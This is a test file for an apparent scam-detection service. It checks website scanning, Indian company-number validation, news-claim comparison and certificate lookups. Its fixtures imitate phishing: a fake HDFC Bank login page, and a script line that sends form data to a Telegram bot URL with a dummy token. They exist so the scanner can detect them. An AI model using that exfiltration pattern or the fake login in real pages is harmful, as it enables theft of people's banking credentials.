// @vitest-environment node
import { describe, expect, it, vi } from "vitest";
import { certificateHistorySignal } from "../../supabase/functions/_shared/scan/checks/domain.ts";
import { compareFigures, conclusion, figures, headlineFits, quotes, sameCopy } from "../../supabase/functions/_shared/news/deep.ts";
import { extractArticle } from "../../supabase/functions/_shared/news/extract.ts";
import { runNewsCheck } from "../../supabase/functions/_shared/news/index.ts";
import { fetchPage } from "../../supabase/functions/_shared/scan/checks/page.ts";
import { companyNumbers } from "../../supabase/functions/_shared/scan/company.ts";
import { contacts, pagesToOpen, readSite } from "../../supabase/functions/_shared/scan/deep.ts";
import { runScan } from "../../supabase/functions/_shared/scan/index.ts";
import { memoryStore } from "../../supabase/functions/_shared/store.ts";
import { parseTarget } from "../../supabase/functions/_shared/scan/url.ts";
import { checkNews } from "../lib/scan/client.ts";
import { briefText, newsBrief, websiteBrief } from "../lib/report/brief.ts";

const NOW = new Date("2026-12-28T06:00:00Z");
const json = (b: unknown, status = 200) => new Response(JSON.stringify(b), { status, headers: { "content-type": "application/json" } });
const page = (body: string, status = 200) => new Response(body, { status, headers: { "content-type": "text/html" } });
const script = (body: string) => new Response(body, { headers: { "content-type": "application/javascript" } });

/** Only these exact addresses exist. Everything asked for is written down. */
function web(routes: Record<string, () => Response>) {
  const asked: string[] = [];
  const fetch = async (url: string) => {
    if (url.startsWith("https://dns.google/")) return json({ Status: 0, Answer: [{ name: "x", type: 1, data: "203.0.113.9" }] });
    asked.push(url);
    if (routes[url]) return routes[url]();
    if (/^https:\/\/(shop|loan|news)\./.test(url)) return page("not found", 404);
    throw new TypeError(`offline: ${url}`);
  };
  return { fetch, asked };
}

const SHOP = `<title>Sharma Sarees</title><a href="/contact-us">Contact</a><a href="/privacy">Privacy</a><a href="/pages/terms">Terms</a>
  <a href="/logout">Log out</a><a href="/verify?token=abc123">Verify</a><a href="/list.pdf">Price list</a><a href="https://other.test/about">Partner</a><p>Handmade sarees from Surat.</p>`;

describe("reading the whole site", () => {
  it("picks telling pages, and never opens links that could do something", async () => {
    const { fetch } = web({ "https://shop.example.in/": () => page(SHOP) });
    const first = await fetchPage(fetch, "https://shop.example.in/");
    expect(pagesToOpen(first, parseTarget(first.finalUrl)).map((l) => new URL(l.url).pathname)).toEqual(["/contact-us", "/privacy", "/pages/terms"]);
  });

  it("collects contact details and company numbers from all pages, and says what doesn't exist", async () => {
    const { fetch, asked } = web({
      "https://shop.example.in/": () => page(SHOP),
      "https://shop.example.in/contact-us": () => page(`<title>Contact us</title><a href="tel:+91 98250 12345">Call</a> care@shop.example.in GSTIN: 27AAPFU0939F1ZV CIN: U72200DL2019PTC123456`),
    });
    const report = await runScan("shop.example.in", {}, { fetch, now: () => NOW, deep: true, background: true });
    expect(report.site).toMatchObject({ phones: ["+919825012345"], emails: ["care@shop.example.in"] });
    expect(report.site?.companyNumbers.map((n) => n.says)).toEqual(["Registered in Maharashtra", "Registered in Delhi in 2019"]);
    expect(report.site?.pages.map((p) => p.result)).toEqual(["read", "missing", "missing"]);
    expect(asked.some((u) => /logout|token/.test(u))).toBe(false);
    expect(report.verdict).toBe("no_red_flags");
    const brief = websiteBrief(report);
    expect(brief.summary).toContain("We read 2 pages of the site");
    expect(brief.lookups.map((l) => l.label)).toContain("GST number search");
    expect(briefText(brief, "x")).toContain("Contact page: /contact-us");
  });

  it("reads one page only, unless a person asked about this one site", async () => {
    const { fetch, asked } = web({ "https://shop.example.in/": () => page(SHOP) });
    const report = await runScan("shop.example.in", {}, { fetch, now: () => NOW, background: true });
    expect(report.site).toBeUndefined();
    expect(asked).not.toContain("https://shop.example.in/contact-us");
  });

  it("finds a fake bank login that the first page hides", async () => {
    const { fetch } = web({
      "https://loan.example.in/": () => page(`<title>Welcome</title><p>Quick help for you</p><a href="/login.php">Continue</a>`),
      "https://loan.example.in/login.php": () => page(`<title>HDFC Bank NetBanking</title><form><input type="password"></form>`),
    });
    const before = await runScan("https://loan.example.in/", {}, { fetch, now: () => NOW });
    const after = await runScan("https://loan.example.in/", {}, { fetch, now: () => NOW, deep: true });
    expect(before.verdict).toBe("no_red_flags");
    expect(after.verdict).toBe("suspicious");
    expect(after.signals.find((s) => s.id === "brand-login")?.summary).toMatch(/^On its sign-in page \(\/login\.php\)/);
  });

  it("doesn't take a page about a brand for a fake login", async () => {
    const { fetch } = web({
      "https://shop.example.in/": () => page(`<title>Repairs</title><a href="/samsung">Phones</a>`),
      "https://shop.example.in/samsung": () => page(`<title>Repair for your PayPal card reader</title><form><input type="password"></form>`),
    });
    const report = await runScan("https://shop.example.in/", {}, { fetch, now: () => NOW, deep: true });
    expect(report.site?.pages[0].result).toBe("read");
    expect(report.verdict).toBe("no_red_flags");
  });

  it("reads the site's own scripts, and finds where typed details go", async () => {
    const { fetch } = web({
      "https://loan.example.in/": () => page(`<title>KYC</title><div id="root"></div><script src="/app.js"></script><script src="/jquery.min.js"></script>`),
      "https://loan.example.in/app.js": () => script(`fetch("https://api.telegram.org/bot"+"1234567890:AA${"x".repeat(33)}");h("input",{type:"password"})`),
    });
    const report = await runScan("https://loan.example.in/", {}, { fetch, now: () => NOW, deep: true });
    expect(report.site?.scripts).toBe(1);
    expect(report.signals.find((s) => s.id === "script-sends-away")?.status).toBe("danger");
  });

  it("notices a page copied from a brand by where its menu leads", async () => {
    const menu = ["a", "b", "c", "d", "e"].map((p) => `<a href="https://www.hdfcbank.com/${p}">x</a>`).join("");
    const { fetch } = web({ "https://loan.example.in/": () => page(`<title>Welcome</title>${menu}<form><input type="password"></form>`) });
    const first = await fetchPage(fetch, "https://loan.example.in/");
    const result = await readSite(first, "x", { fetch }, NOW);
    expect(result?.signals.find((s) => s.id === "copied-page")?.summary).toContain("5 of its 5 links");
  });

  it("warns when the site's number was reported to Trustek", async () => {
    const { store } = memoryStore();
    const hash = async (v: string) => `h:${v}`;
    for (const reporter of ["a", "b", "c"]) await store.addIdentifierReport({ kind: "phone", value_hash: "h:phone:+919825012345", category: null, note: null, reporter });
    const { fetch } = web({ "https://shop.example.in/": () => page(`<title>Shop</title><a href="https://wa.me/919825012345">Chat</a>`) });
    const report = await runScan("https://shop.example.in/", {}, { fetch, store, hash, now: () => NOW, deep: true });
    expect(report.signals.find((s) => s.id === "reported-contact")?.summary).toMatch(/3 people have reported/);
  });

  it("knows a GST number that can't be real, and leaves samples alone", () => {
    const of = (t: string) => companyNumbers(t, NOW);
    expect(of("GST No. 27AAPFU0939F1ZA")[0].valid).toBe(false);
    expect(of("Enter GSTIN, for example 22AAAAA0000A1Z5")).toEqual([]);
    expect(of("U72200DL2031PTC123456")[0].valid).toBe(false);
  });

  it("reads hidden email addresses, and doesn't take prices for phone numbers", () => {
    const hidden = (email: string) => ["2a", ...[...email].map((c) => (c.charCodeAt(0) ^ 0x2a).toString(16).padStart(2, "0"))].join("");
    expect(contacts(`<a data-cfemail="${hidden("help@shop.in")}">x</a>`, "Order 2026122812 costs 1,49,999").emails).toEqual(["help@shop.in"]);
    expect(contacts("", "Order 9825012345 costs 1,49,999").phones).toEqual([]);
  });
});

const story = (body: string, title = "Bridge collapse in Morbi kills 20 people, rescue continues") =>
  `<meta property="og:title" content="${title}"><meta name="author" content="A"><article>${body.split("\n").map((p) => `<p>${p}</p>`).join("")}</article>`;
const OWN = `At least 20 people were killed when a bridge collapsed in Morbi on Sunday evening, officials said.
Gujarat Chief Minister Bhupendra Patel announced Rs 4 lakh for the families of those who died.
"We will find out who allowed this bridge to open without a safety certificate", the minister told reporters.
The bridge in Morbi was opened again only four days earlier after repairs by a private company.`;
const THEIRS = `At least 12 people were killed when the bridge collapsed in Morbi on Sunday evening, police said.
Chief Minister Bhupendra Patel of Gujarat announced ₹4 lakh for the families of those killed, his office said.
Rescue teams from the army and navy worked through the night in the river to find people still missing.`;

describe("reading the whole story", () => {
  const listed = (domain: string) => ({ url: `https://news.${domain}/x`, title: "Bridge collapse in Morbi", seendate: "20261227T101500Z", domain, language: "English" });
  const { fetch } = web({
    "https://news.example.in/morbi": () => page(story(OWN)),
    "https://news.ndtv.com/x": () => page(story(THEIRS, "Morbi bridge collapse: rescue on")),
    "https://news.unrelated.in/x": () => page(story("The cricket team won its third match of the season in Chennai with six wickets left.\n".repeat(4), "Cricket")),
  });
  const withNews = async (url: string) => (url.startsWith("https://api.gdeltproject.org/") ? json({ articles: [listed("ndtv.com"), listed("unrelated.in")] }) : fetch(url));

  it("compares every claim with the other articles", async () => {
    const report = await runNewsCheck({ url: "https://news.example.in/morbi" }, {}, { fetch: withNews, now: () => NOW, deep: true });
    const reading = report.reading!;
    expect(reading.articles.map((a) => a.outlet)).toEqual(["NDTV"]);
    expect(reading.offTopic).toBe(1);
    expect(reading.claims.length).toBeGreaterThan(3);
    expect(reading.claims.find((c) => c.claim.startsWith("At least 20"))?.differ[0]).toMatchObject({ outlet: "NDTV", there: "12 people were killed" });
    expect(reading.claims.find((c) => c.claim.includes("4 lakh"))?.agree).toEqual(["NDTV"]);
    expect(reading.quotes).toEqual([{ quote: expect.stringContaining("safety certificate"), foundIn: [] }]);
    const brief = newsBrief(report);
    expect(brief.facts.map((g) => g.title)).toContain("Claim by claim");
    expect(brief.findings.map((f) => f.label)).toContain("Numbers differ");
  });

  it("stops counting sites whose article is about something else", async () => {
    const run = (deep: boolean) => runNewsCheck({ url: "https://news.example.in/morbi" }, {}, { fetch: withNews, now: () => NOW, deep });
    const [read, unread] = [await run(true), await run(false)];
    expect(unread.reading).toBeUndefined();
    expect(unread.coverage?.independentSites).toBe(2);
    expect(read.coverage).toMatchObject({ independentSites: 1, establishedSites: ["NDTV"] });
    expect(read.headline).toMatch(/^Only one other site/);
  });

  it("doesn't take a story about the opposite for confirmation", async () => {
    const title = "Mata Vaishno Devi pilgrimage resumes after remaining suspended for 3 days due to inclement weather";
    const other = "Vaishno Devi Yatra suspended for third day due to inclement weather, shrine officials said on Sunday evening.\n".repeat(3);
    const pages = web({ "https://news.example.in/yatra": () => page(story(`${title}, officials said on Monday.`, title)), "https://news.ndtv.com/x": () => page(story(other, "Vaishno Devi Yatra suspended")) });
    const net = async (url: string) => (url.startsWith("https://api.gdeltproject.org/") ? json({ articles: [listed("ndtv.com")] }) : pages.fetch(url));
    const report = await runNewsCheck({ url: "https://news.example.in/yatra" }, {}, { fetch: net, now: () => NOW, deep: true });
    expect(report.reading?.articles).toHaveLength(1);
    expect(report.reading?.claims.flatMap((c) => [...c.agree, ...c.differ])).toEqual([]);
  });

  it("compares numbers by what they count", () => {
    expect(figures("On 5 January 2027 at 10 am")).toEqual([]);
    expect(compareFigures("Rs 500 crore for farmers", "a ₹5 billion plan")).toEqual({ agree: true });
    expect(compareFigures("20 killed", "12 people were killed")).toMatchObject({ agree: false });
    expect(figures("will meet on December 28.")).toEqual([]);
    expect(compareFigures("20 killed", "12 stations opened")).toBeNull();
  });

  it("quotes a fact-check's finding, not its list of sources", () => {
    const base = extractArticle(story(OWN), "https://news.example.in/x");
    const of = (body: string, description: string | null = null) => conclusion({ ...base, body, description });
    const claim = "A blog post says that Earth will be dark for six days.";
    const sources = '12, 2020 Check Your Fact, Fact check: Did NASA announce that earth will go dark for 6 days?';
    expect(of(`${claim} NASA has made no such statement at all. We rate this claim Pants on Fire, because it is false. ${sources}`)).toMatch(/^We rate this/);
    expect(of(`${claim} The claim appeared in an article (archived here) published by Daily Buzz Live. NASA did not confirm anything like it.`)).toMatch(/^NASA did not/);
    expect(of(`${claim} We reached out to NASA but did not immediately receive a reply. NASA has not issued any statement like it, and the post cites a director who left in 2017.`)).toMatch(/^NASA has/);
    expect(conclusion({ ...base, title: "No, NASA didn't confirm Earth will go dark", description: null, body: `${claim} We reached out to NASA but did not immediately receive a reply.` })).toMatch(/^No, NASA didn't/);
    expect(of(`${claim} ${sources}`, "No, NASA did not say the Earth will go dark for six days in December.")).toMatch(/^No, NASA/);
  });

  it("spots copied text, quotes and headlines the story doesn't back up", () => {
    expect(sameCopy(OWN, OWN)).toBe(true);
    expect(sameCopy(OWN, THEIRS)).toBe(false);
    expect(quotes('He said "no" and "we will build the longest bridge in the country".')).toHaveLength(1);
    const article = extractArticle(story(OWN), "https://news.example.in/morbi");
    const long = { ...article, body: `${article.body} `.repeat(5) };
    expect(headlineFits(long)).toBe(true);
    expect(headlineFits({ ...long, title: "Nirav Modi Vijay Mallya return to India tomorrow" })).toBe(false);
  });

  it("leaves out headlines of other stories between the paragraphs", () => {
    const body = extractArticle(story(`${OWN}\nBhutan Luxury Car Smuggling Case: ED Raids Homes Of Malayalam Stars Mammootty And Others`), "https://news.example.in/x").body;
    expect(body).toContain("private company");
    expect(body).not.toContain("Bhutan");
    const glued = "The pilgrimage resumed on Wednesday after three days, officials said.Bhutan Luxury Car Smuggling Case: ED Raids Homes Of Malayalam Stars Mammootty, Prithviraj SukumaranThe Vaishno Devi Yatra was suspended on October 5. It reopened when the rain stopped and the track was cleared of stones by workers overnight.";
    const read = extractArticle(`<script type="application/ld+json">${JSON.stringify({ "@type": "NewsArticle", headline: "Yatra resumes", articleBody: glued })}</script>`, "https://news.example.in/x").body;
    expect(read).toContain("officials said. The Vaishno Devi Yatra was suspended on October 5. It reopened");
    expect(read).not.toContain("Bhutan");
  });

  it("isn't slowed down by a page of unclosed tags", () => {
    for (const tag of ["<article", "<meta ", "<p>", "<a href="]) {
      const started = Date.now();
      extractArticle(tag.repeat(60_000), "https://a.example/");
      expect(Date.now() - started).toBeLessThan(2000);
    }
  });
});

describe("when the server runs out of allowance", () => {
  it("asks once more without the full read", async () => {
    vi.useFakeTimers();
    const sent: unknown[] = [];
    vi.stubGlobal("fetch", async (_: string, init: RequestInit) => {
      sent.push(JSON.parse(String(init.body)));
      return sent.length === 1 ? json({ code: "WORKER_RESOURCE_LIMIT" }, 546) : json({ verdict: "cant_tell" });
    });
    const answer = checkNews({ url: "https://a.example/x" });
    await vi.runAllTimersAsync();
    expect((await answer).verdict).toBe("cant_tell");
    expect(sent).toEqual([{ url: "https://a.example/x" }, { url: "https://a.example/x", quick: true }]);
    vi.useRealTimers();
    vi.unstubAllGlobals();
  });
});

describe("certificate history", () => {
  const row = { not_before: "2026-10-01T00:00:00Z", not_after: "2027-10-01T00:00:00Z", dns_names: ["example.in"], issuer: { friendly_name: "Let's Encrypt" } };

  it("asks for the single name when the allowance for whole domains is used up", async () => {
    const fetch = async (url: string) => (url.includes("crt.sh") ? page("", 502) : url.includes("include_subdomains") ? json({}, 429) : json([row]));
    expect((await certificateHistorySignal(fetch, "example.in", NOW)).status).toBe("ok");
  });

  it("says why when neither answers", async () => {
    const fetch = async (url: string) => (url.includes("crt.sh") ? page("", 502) : json({}, 429));
    await expect(certificateHistorySignal(fetch, "example.in", NOW)).rejects.toThrow(/crt\.sh returned HTTP 502; Cert Spotter: Cert Spotter returned HTTP 429/);
  });
});
